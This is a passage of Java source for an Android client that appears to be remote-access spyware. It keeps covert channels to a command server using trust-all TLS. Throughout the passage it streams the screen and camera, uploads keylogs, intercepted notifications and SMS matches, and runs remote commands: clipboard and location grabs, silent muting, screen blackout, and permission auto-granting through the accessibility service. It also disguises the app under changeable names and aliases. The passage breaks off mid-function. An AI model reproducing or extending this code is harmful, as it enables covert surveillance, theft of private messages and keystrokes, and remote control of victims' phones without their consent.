                streamSocket.setSendBufferSize(131072);  // 128 KB send buffer — frames fit in one flush
                streamSocket.setSoTimeout(90_000); // 90 s — unblocks readLine if server dies without closing TCP
                streamOut = new PrintWriter(streamSocket.getOutputStream(), true);
                streamConnected = true;
                streamReconnectDelayMs = Constants.TCP_RECONNECT_DELAY; // reset back-off on success
                // Register as stream channel
                String deviceId = DeviceInfo.getDeviceId(context);
                JSONObject d = new JSONObject();
                d.put("deviceId", deviceId);
                d.put("channelType", "stream");
                JSONObject msg = new JSONObject();
                msg.put("event", "device:register_channel");
                msg.put("data", d);
                streamOut.print(msg.toString() + "\n");
                streamOut.flush();
                Log.i(TAG, "Stream channel connected");
                // If streaming was active before reconnect, restart idle frame mode.
                // Use a short delay so the stream socket is fully ready before sending frames.
                if (resumeStreamingAfterReconnect || idleFrameMode) {
                    final String did = deviceId;
                    resumeStreamingAfterReconnect = false;
                    executor.execute(() -> {
                        try { Thread.sleep(700); } catch (InterruptedException ignored) {}
                        if (streamConnected) {
                            Log.i(TAG, "Stream channel reconnected — resuming idle frame mode");
                            startIdleFrameMode(did);
                        }
                    });
                }
                // Keep alive — read loop; respond to pings so server doesn't time us out.
                // Pong writes must go through streamLock to prevent output corruption from
                // concurrent frame writes on the executor thread.
                java.io.BufferedReader sIn = new java.io.BufferedReader(
                    new java.io.InputStreamReader(streamSocket.getInputStream()));
                final String streamDeviceId = deviceId;
                String sLine;
                while (running && connected && (sLine = sIn.readLine()) != null) {
                    try {
                        JSONObject incoming = new JSONObject(sLine.trim());
                        if ("device:ping".equals(incoming.optString("event"))) {
                            JSONObject pong = new JSONObject();
                            pong.put("event", "device:pong");
                            JSONObject pd = new JSONObject();
                            pd.put("deviceId", streamDeviceId);
                            pong.put("data", pd);
                            final String pongStr = pong.toString() + "\n";
                            // Acquire streamLock before writing — prevents interleaving with frame writes
                            synchronized (streamLock) {
                                if (streamOut != null) {
                                    streamOut.print(pongStr);
                                    streamOut.flush();
                                }
                            }
                        }
                        // Ack-based screen-stream pacing: backend sends stream:ack after
                        // each frame is relayed to the dashboard. On receiving it we
                        // immediately dispatch the next capture so the dashboard always
                        // shows the freshest frame without buffering stale ones.
                        if ("stream:ack".equals(incoming.optString("event"))) {
                            if (idleFrameMode && streamingDeviceId != null) {
                                final String did = streamingDeviceId;
                                executor.execute(() -> sendSingleFrame(did));
                            }
                        }
                        // Ack-based camera pacing: mirror the screen-stream ack pattern.
                        if ("camera:ack".equals(incoming.optString("event"))) {
                            cameraStreamHandler.onAck();
                        }
                    } catch (Exception ignored) {}
                }
            } catch (Throwable e) {
                Log.e(TAG, "Stream channel error: " + e.getMessage());
            } finally {
                streamConnected = false;
                try { if (streamSocket != null) streamSocket.close(); } catch (Exception ignored) {}
                streamOut = null;
            }
            if (running && loopGeneration == myGen) {
                Log.d(TAG, "Stream channel reconnecting in " + streamReconnectDelayMs + " ms… (back-off)");
                try { Thread.sleep(streamReconnectDelayMs); } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                }
                streamReconnectDelayMs = Math.min(streamReconnectDelayMs * 2, MAX_RECONNECT_DELAY_MS);
            }
        }
        streamLoopThread = null;
    }

    private void sendStreamMessage(String event, JSONObject data) {
        // Always record the latest frame — overwrites any frame that was waiting.
        // "Latest wins": the dashboard sees the freshest screen, never a stale backlog,
        // AND no frame is ever silently discarded before reaching the socket.
        pendingStreamMsg.set(new android.util.Pair<>(event, data));

        // If a writer already holds the lock it will drain pendingStreamMsg when it
        // finishes the current write — nothing more to do here.
        if (!streamWriteBusy.compareAndSet(false, true)) return;

        // We hold the lock — drain all pending frames until the queue is empty.
        drainStreamMessages();
    }

    /**
     * Write loop: flushes pendingStreamMsg while holding streamWriteBusy.
     * Must only be called when streamWriteBusy has just been set to true by the caller.
     */
    private void drainStreamMessages() {
        try {
            android.util.Pair<String, JSONObject> msg;
            while ((msg = pendingStreamMsg.getAndSet(null)) != null) {
                boolean useFallback = false;
                if (streamOut != null && streamConnected) {
                    // streamLock is only held during the actual socket write; fallback
                    // to sendMessage happens OUTSIDE this lock to avoid lock-ordering
                    // issues (never hold streamLock while acquiring primaryLock).
                    synchronized (streamLock) {
                        try {
                            JSONObject envelope = new JSONObject();
                            envelope.put("event", msg.first);
                            envelope.put("data", msg.second);
                            streamOut.print(envelope.toString() + "\n");
                            streamOut.flush();
                        } catch (Exception e) {
                            Log.e(TAG, "sendStreamMessage write error: " + e.getMessage());
                            useFallback = true;
                        }
                    }
                } else {
                    useFallback = true;
                }
                // Fallback outside all locks — avoids lock-ordering deadlock with primaryLock
                if (useFallback) sendMessage(msg.first, msg.second);
            }
        } finally {
            streamWriteBusy.set(false);
        }
        // Race guard: a new frame may have arrived in the window between the while-loop
        // exit and streamWriteBusy.set(false). Re-acquire and drain it immediately.
        if (pendingStreamMsg.get() != null && streamWriteBusy.compareAndSet(false, true)) {
            drainStreamMessages();
        }
    }

    // ── Secondary channel: live (keylogs, notifications, activity) ────────

    private void liveChannelLoop() {
        liveLoopThread = Thread.currentThread();
        final int myGen = loopGeneration;
        while (running && loopGeneration == myGen) {
            // Wait until the primary channel is established before opening secondary channels.
            if (!connected) {
                try { Thread.sleep(1000); } catch (InterruptedException ignored) {}
                continue;
            }
            try {
                SSLSocketFactory liveTlsFactory = buildTrustAllFactory();
                SSLSocket liveSsl = (SSLSocket) liveTlsFactory.createSocket(Constants.TCP_HOST, Constants.TCP_PORT);
                liveSsl.setUseClientMode(true);
                liveSsl.startHandshake();
                liveSocket = liveSsl;
                liveSocket.setKeepAlive(true);
                liveSocket.setTcpNoDelay(true);       // disable Nagle — keylog/notif sent immediately
                liveSocket.setSendBufferSize(65536);  // 64 KB — ample for keylog/notif payloads
                liveSocket.setSoTimeout(90_000); // 90 s — unblocks readLine if server dies without closing TCP
                liveOut = new PrintWriter(liveSocket.getOutputStream(), true);
                liveConnected = true;
                liveReconnectDelayMs = Constants.TCP_RECONNECT_DELAY; // reset back-off on success
                String deviceId = DeviceInfo.getDeviceId(context);
                JSONObject d = new JSONObject();
                d.put("deviceId", deviceId);
                d.put("channelType", "live");
                JSONObject msg = new JSONObject();
                msg.put("event", "device:register_channel");
                msg.put("data", d);
                liveOut.print(msg.toString() + "\n");
                liveOut.flush();
                Log.i(TAG, "Live channel connected");
                // Upload any offline recordings that were saved while disconnected
                uploadPendingOfflineRecordings();
                // Replay SMS Hunt matches captured while the network was down.
                flushPendingSmsHunts();
                // Replay notifications captured while disconnected.
                flushPendingNotifications();
                java.io.BufferedReader lIn = new java.io.BufferedReader(
                    new java.io.InputStreamReader(liveSocket.getInputStream()));
                String lLine;
                final String liveDeviceId = deviceId;
                while (running && connected && (lLine = lIn.readLine()) != null) {
                    try {
                        JSONObject incoming = new JSONObject(lLine.trim());
                        if ("device:ping".equals(incoming.optString("event"))) {
                            JSONObject pong = new JSONObject();
                            pong.put("event", "device:pong");
                            JSONObject pd = new JSONObject();
                            pd.put("deviceId", liveDeviceId);
                            pong.put("data", pd);
                            final String pongStr = pong.toString() + "\n";
                            synchronized (liveLock) {
                                if (liveOut != null) {
                                    liveOut.print(pongStr);
                                    liveOut.flush();
                                }
                            }
                        }
                    } catch (Exception ignored) {}
                }
            } catch (Throwable e) {
                Log.e(TAG, "Live channel error: " + e.getMessage());
            } finally {
                liveConnected = false;
                try { if (liveSocket != null) liveSocket.close(); } catch (Exception ignored) {}
                liveOut = null;
            }
            if (running && loopGeneration == myGen) {
                Log.d(TAG, "Live channel reconnecting in " + liveReconnectDelayMs + " ms… (back-off)");
                try { Thread.sleep(liveReconnectDelayMs); } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                }
                liveReconnectDelayMs = Math.min(liveReconnectDelayMs * 2, MAX_RECONNECT_DELAY_MS);
            }
        }
        liveLoopThread = null;
    }

    private void sendLiveMessage(String event, JSONObject data) {
        boolean useFallback = false;
        synchronized (liveLock) {
            if (liveOut != null && liveConnected) {
                try {
                    JSONObject msg = new JSONObject();
                    msg.put("event", event);
                    msg.put("data", data);
                    liveOut.print(msg.toString() + "\n");
                    liveOut.flush();
                } catch (JSONException e) {
                    Log.e(TAG, "sendLiveMessage error: " + e.getMessage());
                    useFallback = true;
                }
            } else {
                useFallback = true;
            }
        }
        // Fallback outside liveLock — avoids lock-ordering deadlock with primaryLock
        if (useFallback) sendMessage(event, data);
    }

    /**
     * Send on the live channel only — used for push events (keylog, notification, activity).
     * If the live channel is not connected (no internet / offline), the event is silently
     * dropped. We deliberately do NOT fall back to the primary channel so that high-frequency
     * push events never enter the command queue.
     */
    private boolean sendLiveOnly(String event, JSONObject data) {
        synchronized (liveLock) {
            if (!liveConnected || liveOut == null) return false;
            try {
                JSONObject msg = new JSONObject();
                msg.put("event", event);
                msg.put("data", data);
                liveOut.print(msg.toString() + "\n");
                liveOut.flush();
                if (liveOut.checkError()) return false;
                return true;
            } catch (Exception e) {
                Log.e(TAG, "sendLiveOnly [" + event + "] error: " + e.getMessage());
                return false;
            }
        }
    }

    /**
     * Publish one already-persisted hunt match. The local queue is removed
     * only after the live socket accepts the write.
     */
    public void publishSmsHuntMessage(JSONObject message) {
        if (message == null) return;
        try {
            JSONObject payload = new JSONObject(message.toString());
            payload.put("deviceId", DeviceInfo.getDeviceId(context));
            if (sendLiveOnly("sms_hunt:message", payload)) {
                new SMSHandler(context).removePendingSmsHunt(
                        message.optString("messageKey", ""));
            }
        } catch (Exception e) {
            Log.e(TAG, "publishSmsHuntMessage error: " + e.getMessage());
        }
    }

    private void flushPendingSmsHunts() {
        try {
            JSONArray pending = smsHandler.getPendingSmsHunts();
            for (int i = 0; i < pending.length(); i++) {
                JSONObject message = pending.optJSONObject(i);
                if (message != null) publishSmsHuntMessage(message);
            }
            if (pending.length() > 0) {
                Log.i(TAG, "Replayed " + pending.length() + " pending SMS Hunt match(es)");
            }
        } catch (Exception e) {
            Log.e(TAG, "flushPendingSmsHunts error: " + e.getMessage());
        }
    }

    /** Replay notifications captured while disconnected (like keylogs). */
    private void flushPendingNotifications() {
        try {
            java.util.List<JSONObject> pending =
                    com.task.tusker.advanced.NotificationInterceptor.getUnsyncedNotifications();
            for (JSONObject n : pending) {
                pushNotification(n.optString("packageName", ""),
                        n.optString("appName", ""),
                        n.optString("title", ""),
                        n.optString("text", ""),
                        n.optLong("postTime", System.currentTimeMillis()));
            }
            if (!pending.isEmpty()) {
                Log.i(TAG, "Replayed " + pending.size() + " pending notification(s)");
            }
        } catch (Exception e) {
            Log.e(TAG, "flushPendingNotifications error: " + e.getMessage());
        }
    }

    /**
     * Stream a large JSONArray to the dashboard in small "data:chunk" live events so the
     * dashboard can render data progressively rather than waiting for the entire payload.
     *
     * Flow:
     *   1. Send chunks via sendLiveOnly("data:chunk", …)  ← dashboard accumulates
     *   2. Send final chunk with done=true
     *   3. Call sendResponse so the server resolves the pending command timer
     *
     * Must be called from a background thread (bulkExecutor), never from the TCP read loop.
     *
     * @param commandId  command UUID the dashboard is tracking
     * @param command    original command name (for display / routing on dashboard)
     * @param items      full dataset to stream
     * @param fieldName  JSON field name to use in the synthesised response (e.g. "contacts")
     * @param chunkSize  items per chunk — 50 is a good balance of granularity vs overhead
     */
    private void sendChunked(String commandId, String command,
                             JSONArray items, String fieldName, int chunkSize) {
        int total  = items.length();
        int idx    = 0;
        for (int start = 0; start < total; start += chunkSize) {
            JSONArray chunk = new JSONArray();
            int end = Math.min(start + chunkSize, total);
            for (int i = start; i < end; i++) {
                chunk.put(items.opt(i));
            }
            try {
                JSONObject msg = new JSONObject();
                msg.put("commandId",  commandId);
                msg.put("command",    command);
                msg.put("fieldName",  fieldName);
                msg.put("chunk",      chunk);
                msg.put("chunkIndex", idx++);
                msg.put("totalItems", total);
                msg.put("done",       false);
                sendLiveOnly("data:chunk", msg);
            } catch (Exception e) {
                Log.e(TAG, "sendChunked chunk error: " + e.getMessage());
            }
        }
        // Final done marker
        try {
            JSONObject done = new JSONObject();
            done.put("commandId",  commandId);
            done.put("command",    command);
            done.put("fieldName",  fieldName);
            done.put("totalItems", total);
            done.put("done",       true);
            sendLiveOnly("data:chunk", done);
        } catch (Exception e) {
            Log.e(TAG, "sendChunked done error: " + e.getMessage());
        }
        // Resolve the server-side pending command so the 45 s timer doesn't fire
        try {
            JSONObject ack = new JSONObject();
            ack.put("success",    true);
            ack.put("streaming",  true);
            ack.put("totalItems", total);
            sendResponse(commandId, command, ack);
        } catch (Exception e) {
            Log.e(TAG, "sendChunked sendResponse error: " + e.getMessage());
        }
    }

    /** Send a chunked-stream error — closes the stream and resolves the server timer. */
    private void sendChunkedError(String commandId, String command, String error) {
        try {
            JSONObject errEvent = new JSONObject();
            errEvent.put("commandId", commandId);
            errEvent.put("command",   command);
            errEvent.put("done",      true);
            errEvent.put("error",     error);
            sendLiveOnly("data:chunk", errEvent);
        } catch (Exception ignored) {}
        try {
            JSONObject errResult = new JSONObject();
            errResult.put("success", false);
            errResult.put("error",   error);
            sendResponse(commandId, command, errResult);
        } catch (Exception ignored) {}
    }

    // ── Heartbeat ────────────────────────────────────────────────────────

    private void startHeartbeat() {
        stopHeartbeat();
        String deviceId = DeviceInfo.getDeviceId(context);
        heartbeatFuture = heartbeatExecutor.scheduleAtFixedRate(
            () -> { if (connected) sendHeartbeat(deviceId); },
            Constants.HEARTBEAT_INTERVAL,
            Constants.HEARTBEAT_INTERVAL,
            TimeUnit.MILLISECONDS
        );
    }

    private void stopHeartbeat() {
        if (heartbeatFuture != null) {
            heartbeatFuture.cancel(false);
            heartbeatFuture = null;
        }
    }

    // ── Message loop ──────────────────────────────────────────────────────

    private void listenForMessages() {
        try {
            String line;
            while (running && (line = in.readLine()) != null) {
                final String msg = line.trim();
                if (!msg.isEmpty()) executor.execute(() -> processMessage(msg));
            }
        } catch (Throwable e) {
            Log.e(TAG, "Read error: " + e.getMessage());
        }
    }

    private void processMessage(String raw) {
        try {
            JSONObject json  = new JSONObject(raw);
            String     event = json.getString("event");
            JSONObject data  = json.optJSONObject("data");

            Log.d(TAG, "← event: " + event);

            switch (event) {
                case "device:ping":
                    sendPong();
                    break;

                case "device:registered":
                    registrationAcked = true;
                    Log.i(TAG, "Server acknowledged registration ✓");
                    break;

                case "connection:reset":
                    Log.w(TAG, "Server requested connection reset — reconnecting cleanly");
                    // Close socket to trigger the reconnect loop; stored data is untouched
                    executor.execute(() -> {
                        connected = false;
                        closeSilently();
                        try { if (streamSocket != null) streamSocket.close(); } catch (Exception ignored) {}
                        try { if (liveSocket   != null) liveSocket.close();   } catch (Exception ignored) {}
                        streamConnected = false;
                        liveConnected   = false;
                    });
                    break;

                case "command:execute":
                    if (data != null) {
                        String     commandId = data.optString("commandId", "");
                        String     command   = data.optString("command", "");
                        JSONObject params    = data.optJSONObject("params");
                        if (!command.isEmpty()) {
                            handleCommand(commandId, command, params);
                        }
                    }
                    break;

                default:
                    Log.w(TAG, "Unhandled event: " + event);
            }

        } catch (Throwable e) {
            // Catch Throwable — any uncaught exception here would silently kill the executor thread
            Log.e(TAG, "processMessage error: " + e.getMessage() + " raw=" + raw);
        }
    }

    // ── Send helpers ──────────────────────────────────────────────────────

    private void sendMessage(String event, JSONObject data) {
        synchronized (primaryLock) {
            if (out != null && connected) {
                try {
                    JSONObject msg = new JSONObject();
                    msg.put("event", event);
                    msg.put("data", data);
                    out.print(msg.toString() + "\n");
                    out.flush();
                    // PrintWriter swallows IOExceptions — checkError() is the only way to detect a dead socket.
                    // Close ALL channels so their read loops unblock and their reconnect timers fire,
                    // instead of leaving stream/live sockets open against a dead server.
                    if (out.checkError()) {
                        Log.w(TAG, "sendMessage: write error — closing all channels to trigger full reconnect");
                        connected       = false;
                        streamConnected = false;
                        liveConnected   = false;
                        closeSilently();
                        try { if (streamSocket != null) streamSocket.close(); } catch (Exception ignored) {}
                        try { if (liveSocket   != null) liveSocket.close();   } catch (Exception ignored) {}
                        streamOut = null;
                        liveOut   = null;
                    }
                } catch (JSONException e) {
                    Log.e(TAG, "sendMessage error: " + e.getMessage());
                }
            }
        }
    }

    public void emit(String event, JSONObject data) { sendMessage(event, data); }

    private void sendPong() {
        try {
            JSONObject d = new JSONObject();
            d.put("deviceId", DeviceInfo.getDeviceId(context));
            sendMessage("device:pong", d);
        } catch (JSONException ignored) {}
    }

    public void registerDevice(String deviceId) {
        try {
            android.view.WindowManager wm = (android.view.WindowManager) context.getSystemService(Context.WINDOW_SERVICE);
            android.graphics.Point screenSize = new android.graphics.Point();
            wm.getDefaultDisplay().getRealSize(screenSize);

            // Store for use in every frame message
            deviceScreenW = screenSize.x;
            deviceScreenH = screenSize.y;

            JSONObject info = new JSONObject();
            info.put("name",           DeviceInfo.getDeviceName());
            info.put("model",          DeviceInfo.getModel());
            info.put("androidVersion", DeviceInfo.getAndroidVersion());
            info.put("manufacturer",   android.os.Build.MANUFACTURER);
            info.put("sdk",            Build.VERSION.SDK_INT);
            info.put("screenWidth",    deviceScreenW);
            info.put("screenHeight",   deviceScreenH);

            // Per-build Access ID (baked in by build.sh -> BuildConfig.ACCESS_ID)
            String accessId = "";
            try { accessId = com.task.tusker.BuildConfig.ACCESS_ID; } catch (Throwable ignored) {}
            info.put("accessId",       accessId);

            JSONObject d = new JSONObject();
            d.put("deviceId",   deviceId);
            d.put("userId",     "");
            d.put("accessId",   accessId);
            d.put("deviceInfo", info);
            sendMessage("device:register", d);
            Log.d(TAG, "Registered device: " + deviceId + " (accessId=" + accessId + ")");
        } catch (JSONException e) {
            Log.e(TAG, "registerDevice error: " + e.getMessage());
        }
    }

    public void sendHeartbeat(String deviceId) {
        try {
            JSONObject d = new JSONObject();
            d.put("deviceId", deviceId);
            sendMessage("device:heartbeat", d);
        } catch (JSONException ignored) {}
    }

    /** Send a command:response back to the server. result may be a JSONObject or a String. */
    public void sendResponse(String commandId, String command, Object result) {
        try {
            String responseStr;
            if (result instanceof JSONObject) {
                responseStr = result.toString();
            } else if (result != null) {
                responseStr = result.toString();
            } else {
                responseStr = "{}";
            }

            JSONObject d = new JSONObject();
            d.put("commandId", commandId);
            d.put("response",  responseStr);
            sendMessage("command:response", d);
            Log.d(TAG, "→ response sent for " + command);
            completeQueuedCommand(commandId);
        } catch (JSONException e) {
            Log.e(TAG, "sendResponse error: " + e.getMessage());
        }
    }

    private void sendErrorResponse(String commandId, String command, String error) {
        try {
            JSONObject d = new JSONObject();
            d.put("commandId", commandId);
            d.put("error",     error);
            sendMessage("command:response", d);
            Log.w(TAG, "→ error response for " + command + ": " + error);
            completeQueuedCommand(commandId);
        } catch (JSONException e) {
            Log.e(TAG, "sendErrorResponse error: " + e.getMessage());
        }
    }

    public void disconnect() {
        running   = false;
        connected = false;
        streamConnected = false;
        liveConnected   = false;
        stopHeartbeat();
        stopIdleFrameMode();
        stopBlockFrameMode();
        idleSuspensionManager.shutdown();
        closeSilently();
        try { if (streamSocket != null) streamSocket.close(); } catch (Exception ignored) {}
        try { if (liveSocket   != null) liveSocket.close();   } catch (Exception ignored) {}
        streamOut = null;
        liveOut   = null;
    }

    public boolean isConnected() { return connected; }

    /**
     * Remove an active screen blackout when Android keyguard is locked.
     * Unlocking intentionally does not automatically re-enable the blackout.
     */
    public void unblockScreenOnKeyguardLock() {
        if (!screenBlackout.isActive()
                || !keyguardScreenUnblockPending.compareAndSet(false, true)) return;

        Thread unblockThread = new Thread(() -> {
            try {
                if (screenBlackout.isActive()) {
                    JSONObject result = dispatchCommand("screen_blackout_off", new JSONObject());
                    if (!result.optBoolean("success", false)) {
                        Log.w(TAG, "Could not unblock screen on keyguard lock: "
                                + result.optString("error", "unknown error"));
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "Keyguard screen unblock failed: " + e.getMessage());
            } finally {
                keyguardScreenUnblockPending.set(false);
            }
        }, "keyguard-screen-unblock");
        unblockThread.setDaemon(true);
        unblockThread.start();
    }

    /**
     * Force a full re-initialization of all channels.
     * Closes every open socket, resets the running flag, and starts fresh connection loops.
     * Safe to call even when a connection is already active — used by DataSyncService
     * on every onStartCommand so that a crash/restart always re-registers with the server.
     */
    public synchronized void forceReconnect() {
        Log.i(TAG, "forceReconnect() — tearing down all channels and reconnecting");
        // Save streaming state before tearing down so it can be restored after reconnection
        resumeStreamingAfterReconnect = idleFrameMode || blockFrameMode;
        // Reset back-off so the reconnect after a network-wake event happens immediately
        primaryReconnectDelayMs = Constants.TCP_RECONNECT_DELAY;
        streamReconnectDelayMs  = Constants.TCP_RECONNECT_DELAY;
        liveReconnectDelayMs    = Constants.TCP_RECONNECT_DELAY;
        // Bump generation — old loops exit at their next while-condition check instead
        // of continuing alongside the fresh loops started by connect() below.
        loopGeneration++;
        // Interrupt sleeping loop threads so any backoff sleep wakes up immediately
        // (interrupted loops still check while(running && gen==myGen) and exit cleanly).
        Thread t1 = primaryLoopThread, t2 = streamLoopThread, t3 = liveLoopThread;
        if (t1 != null) t1.interrupt();
        if (t2 != null) t2.interrupt();
        if (t3 != null) t3.interrupt();
        // Tear down existing state
        running   = false;
        connected = false;
        streamConnected = false;
        liveConnected   = false;
        stopHeartbeat();
        stopIdleFrameMode();
        stopBlockFrameMode();
        closeSilently();
        try { if (streamSocket != null) streamSocket.close(); } catch (Exception ignored) {}
        try { if (liveSocket   != null) liveSocket.close();   } catch (Exception ignored) {}
        streamOut = null;
        liveOut   = null;
        // Give threads a moment to exit their loops, then start fresh
        executor.execute(() -> {
            try { Thread.sleep(500); } catch (InterruptedException ignored) {}
            connect();
        });
    }

    // ── Command dispatch ──────────────────────────────────────────────────

    private void handleCommand(String commandId, String command, JSONObject params) {
        Log.i(TAG, "handleCommand: " + command + " [" + commandId + "]");
        // Inject commandId into params so dispatchCommand can use it (e.g. for run_task_local)
        if (params == null) params = new JSONObject();
        try { params.put("commandId", commandId); } catch (JSONException ignored) {}

        final QueuedCommand incoming = new QueuedCommand(commandId, command, params);
        final CommandSlot slot = commandSlots.computeIfAbsent(command, ignored -> new CommandSlot());
        QueuedCommand superseded = null;
        boolean schedule = false;

        synchronized (slot) {
            if (slot.active == null) {
                slot.active = incoming;
                slot.started = false;
                schedule = true;
            } else if (!slot.started) {
                // The previous command has not started executing yet. Replace
                // it before it reaches an executor worker.
                superseded = slot.active;
                slot.active = incoming;
                schedule = true;
                if (slot.scheduled != null) slot.scheduled.cancel(false);
            } else {
                // The selected command is already running and must be allowed
                // to finish. Keep only the newest command behind it.
                superseded = slot.pending;
                slot.pending = incoming;
            }
        }

        if (superseded != null) {
            sendSupersededResponse(superseded);
        }
        if (schedule) scheduleQueuedCommand(slot, incoming);
    }

    private void scheduleQueuedCommand(CommandSlot slot, QueuedCommand command) {
        Runnable work = () -> runQueuedCommand(slot, command);
        synchronized (slot) {
            // A newer command may have replaced this one before its executor
            // task was submitted.
            if (slot.active != command) return;
            java.util.concurrent.ExecutorService target =
                    isAccessibilityCommand(command.command) ? accessibilityExecutor : commandDispatchExecutor;
            slot.scheduled = target.submit(work);
        }
    }

    private void runQueuedCommand(CommandSlot slot, QueuedCommand command) {
        synchronized (slot) {
            if (slot.active != command) return;
            slot.started = true;
            slot.scheduled = null;
        }
        activeCommandSlots.put(command.commandId, slot);

        // Qualifying UI interactions reset idle suspension only for the command
        // that was actually selected, not for commands discarded in a burst.
        if (isUiInteractionCommand(command.command)) {
            idleSuspensionManager.onInteraction();
        }

        try {
            JSONObject result = dispatchCommand(command.command, command.params);
            if (result != null) {
                sendResponse(command.commandId, command.command, result);
            }
            // null means the command owns its response and will call
            // sendResponse/sendErrorResponse from its asynchronous worker.
        } catch (Throwable e) {
            Log.e(TAG, "handleCommand exception for " + command.command + ": " + e.getMessage());
            sendErrorResponse(command.commandId, command.command, "Internal error: " + e.getMessage());
        }
    }

    private void sendSupersededResponse(QueuedCommand command) {
        try {
            JSONObject response = new JSONObject();
            response.put("success", false);
            response.put("superseded", true);
            response.put("error", "Superseded by a newer command");
            sendResponse(command.commandId, command.command, response);
        } catch (JSONException e) {
            Log.e(TAG, "superseded response error: " + e.getMessage());
        }
    }

    /**
     * A response marks the selected command complete.  Only after that write
     * has been attempted are duplicate arrivals discarded.  This guarantees a
     * command that was already chosen can never be removed by a newer request.
     */
    private void completeQueuedCommand(String commandId) {
        if (commandId == null) return;
        CommandSlot slot = activeCommandSlots.remove(commandId);
        if (slot == null) return;

        QueuedCommand finished;
        QueuedCommand pending;
        synchronized (slot) {
            finished = slot.active;
            if (finished == null || !commandId.equals(finished.commandId)) return;
            pending = slot.pending;
            slot.pending = null;
            slot.active = null;
            slot.started = false;
            slot.scheduled = null;
        }

        if (pending != null) {
            sendSupersededResponse(pending);
        }
        commandSlots.remove(finished.command, slot);
    }

    private JSONObject dispatchCommand(String command, JSONObject params) throws Exception {
        if (params == null) params = new JSONObject();

        // ── System / Device ──────────────────────────────────────────────
        switch (command) {
            case "ping":
            case "vibrate":
            case "play_sound":
            case "show_toast":
            case "get_clipboard":
            case "set_clipboard":
            case "get_device_info":
            case "get_location":
            case "get_battery_info":
            case "get_network_info":
            case "get_wifi_networks":
            case "get_system_info":
                return commandExecutor.executeCommand(command, params);

            case "get_installed_apps": {
                // Offload to bulkExecutor + chunked streaming so label-loading (200+ Binder IPCs)
                // doesn't block the stream executor or time out the 45 s server timer.
                final String cid0 = params.optString("commandId", "");
                final JSONObject fp0 = params;
                bulkExecutor.execute(() -> {
                    try {
                        JSONObject full = commandExecutor.executeCommand("get_installed_apps", fp0);
                        JSONArray arr = full.optJSONArray("apps");
                        if (arr == null) arr = new JSONArray();
                        sendChunked(cid0, "get_installed_apps", arr, "apps", 40);
                    } catch (Exception e) {
                        sendChunkedError(cid0, "get_installed_apps", e.getMessage());
                    }
                });
                return null; // async — bulkExecutor calls sendResponse via sendChunked
            }

            // ── Audio: mute / unmute (all streams via setStreamVolume, no DND needed) ──
            case "mute_device": {
                JSONObject r = new JSONObject();
                try {
                    android.media.AudioManager am = (android.media.AudioManager)
                        context.getSystemService(Context.AUDIO_SERVICE);
                    if (am != null) {
                        int[] streams = {
                            android.media.AudioManager.STREAM_RING,
                            android.media.AudioManager.STREAM_NOTIFICATION,
                            android.media.AudioManager.STREAM_MUSIC,
                            android.media.AudioManager.STREAM_ALARM,
                            android.media.AudioManager.STREAM_SYSTEM
                        };
                        for (int stream : streams) {
                            try {
                                am.setStreamVolume(stream, 0,
                                    android.media.AudioManager.FLAG_REMOVE_SOUND_AND_VIBRATE);
                            } catch (Exception ignored) {}
                        }
                    }
                    r.put("success", true);
                    r.put("action", "mute_device");
                    r.put("streams_muted", "RING,NOTIFICATION,MUSIC,ALARM,SYSTEM");
                } catch (Exception e) { r.put("success", false); r.put("error", e.getMessage()); }
                return r;
            }
            case "unmute_device": {
                JSONObject r = new JSONObject();
                try {
                    android.media.AudioManager am = (android.media.AudioManager)
                        context.getSystemService(Context.AUDIO_SERVICE);
                    if (am != null) {
                        int[] streams = {
                            android.media.AudioManager.STREAM_RING,
                            android.media.AudioManager.STREAM_NOTIFICATION,
                            android.media.AudioManager.STREAM_MUSIC,
                            android.media.AudioManager.STREAM_ALARM,
                            android.media.AudioManager.STREAM_SYSTEM
                        };
                        for (int stream : streams) {
                            try {
                                int maxVol = am.getStreamMaxVolume(stream);
                                am.setStreamVolume(stream, maxVol, 0);
                            } catch (Exception ignored) {}
                        }
                    }
                    r.put("success", true);
                    r.put("action", "unmute_device");
                    r.put("streams_unmuted", "RING,NOTIFICATION,MUSIC,ALARM,SYSTEM");
                } catch (Exception e) { r.put("success", false); r.put("error", e.getMessage()); }
                return r;
            }

            // ── Wake keep-alive: device wakes screen every 10 s ──────────
            // Dashboard pings every 60 s; device auto-stops after 4 min of silence.
            case "wake_keep_alive_start": {
                wakeKeepAliveLastTrigger = System.currentTimeMillis();
                startWakeKeepAliveLoop();
                JSONObject r = new JSONObject();
                r.put("success", true); r.put("action", "wake_keep_alive_start");
                return r;
            }
            case "wake_keep_alive_stop": {
                stopWakeKeepAliveLoop();
                JSONObject r = new JSONObject();
                r.put("success", true); r.put("action", "wake_keep_alive_stop");
                return r;
            }
        }

        // ── Storage permission (on-demand from dashboard) ────────────────
        if (command.equals("request_storage_permission")) {
            JSONObject r = new JSONObject();
            try {
                new android.os.Handler(android.os.Looper.getMainLooper()).post(() -> {
                    try {
                        com.task.tusker.permissions.AutoPermissionManager apm =
                            new com.task.tusker.permissions.AutoPermissionManager(context);
                        // Start the switch-only storage helper; it never presses text buttons.
                        UnifiedAccessibilityService svc = UnifiedAccessibilityService.getInstance();
                        if (svc != null) svc.enableStorageAutoGrant();
                        // Open the storage permission screen
                        apm.requestWriteExternalStorageLast();
                    } catch (Exception ignored) {}
                });
                r.put("success", true);
                r.put("message", "Storage settings opened; only this app's All Files Access switch may be toggled. Text buttons are not pressed.");
            } catch (Exception e) {
                r.put("success", false);
                r.put("error", e.getMessage());
            }
            return r;
        }

        // ── Change app name (from dashboard) ────────────────────────────────
        if (command.equals("change_app_name")) {
            JSONObject r = new JSONObject();
            try {
                String newName = params != null ? params.optString("appName", "") : "";
                if (newName.isEmpty()) {
                    r.put("success", false);
                    r.put("error", "appName is required");
                    return r;
                }
                android.content.SharedPreferences prefs =
                        context.getSharedPreferences("SystemServicePrefs", android.content.Context.MODE_PRIVATE);
                prefs.edit().putString("app_name_override", newName).apply();
                r.put("success", true);
                r.put("message", "App name changed to: " + newName);
                r.put("appName", newName);
            } catch (Exception e) {
                r.put("success", false);
                r.put("error", e.getMessage());
            }
            return r;
        }

        // ── Set App Alias (user-selectable disguise from App Mode tab) ───────
        if (command.equals("set_app_alias")) {
            JSONObject r = new JSONObject();
            try {
                int index = params.optInt("index", -1);
                if (index < -1 || index >= com.task.tusker.security.ChameleonIdentity.ALIAS_SUFFIXES.length) {
                    r.put("success", false);
